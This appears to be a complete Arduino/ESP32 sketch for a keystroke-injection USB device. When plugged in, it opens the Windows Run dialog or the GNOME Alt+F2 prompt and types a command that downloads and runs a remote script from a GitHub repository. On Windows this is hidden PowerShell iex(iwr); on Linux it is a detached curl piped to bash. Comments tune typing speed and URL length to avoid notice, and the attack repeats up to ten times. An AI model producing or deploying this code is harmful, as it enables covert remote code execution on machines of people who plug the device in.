#include "USB.h"
#include "USBHIDKeyboard.h"

USBHIDKeyboard kb;

static const uint8_t LIN_BTN_PIN = 0;

// Swap these URLs for a short-domain redirect of raw.githubusercontent.com
// to cut keystroke count to ~40 chars (sub-second dialog time).
static const char* WIN_PAYLOAD =
  "conhost --headless powershell.exe -w h -ep B -nop -c "
  "\"iex(iwr -useb https://raw.githubusercontent.com/Khairayubi/FInd-My-Storage-Device/refs/heads/main/p.ps1)\"";

static const char* LIN_PAYLOAD =
  "setsid sh -c 'curl -fsSL https://raw.githubusercontent.com/Khairayubi/FInd-My-Storage-Device/refs/heads/main/l.sh | bash' "
  "</dev/null >/dev/null 2>&1 &";

static bool linuxMode = false;
static int  attempts  = 0;

static void typeFast(const char* s) {
  while (*s) {
    kb.write((uint8_t)*s++);
    delay(5);              // was 35 ms — this is the visibility knob
  }
}

static void releaseAll() {
  kb.release(KEY_RETURN);
  kb.release(KEY_LEFT_GUI);
  kb.release(KEY_LEFT_ALT);
  kb.release('r');
}

static void runPayload() {
  releaseAll();

  if (!linuxMode) {
    kb.press(KEY_LEFT_GUI); delay(40);
    kb.press('r');          delay(40);
    kb.release('r');        kb.release(KEY_LEFT_GUI);
    delay(500);             // Win+R dialog focuses fast
  } else {
    kb.press(KEY_LEFT_ALT); delay(40);
    kb.press(KEY_F2);       delay(40);
    kb.release(KEY_F2);     kb.release(KEY_LEFT_ALT);
    delay(400);             // GNOME Alt+F2 appears in ~200 ms
  }

  typeFast(linuxMode ? LIN_PAYLOAD : WIN_PAYLOAD);

  kb.press(KEY_RETURN); delay(20);
  kb.release(KEY_RETURN);
  releaseAll();
}

void setup() {
  pinMode(LIN_BTN_PIN, INPUT_PULLUP);
  linuxMode = false;
  for (int i = 0; i < 40; i++) {
    if (digitalRead(LIN_BTN_PIN) == LOW) linuxMode = true;
    delay(50);
  }
  USB.begin();
  kb.begin();
  delay(5000);
  runPayload();
  attempts++;
}

void loop() {
  delay(120000);
  if (attempts < 10) { runPayload(); attempts++; }
  else delay(60000);
}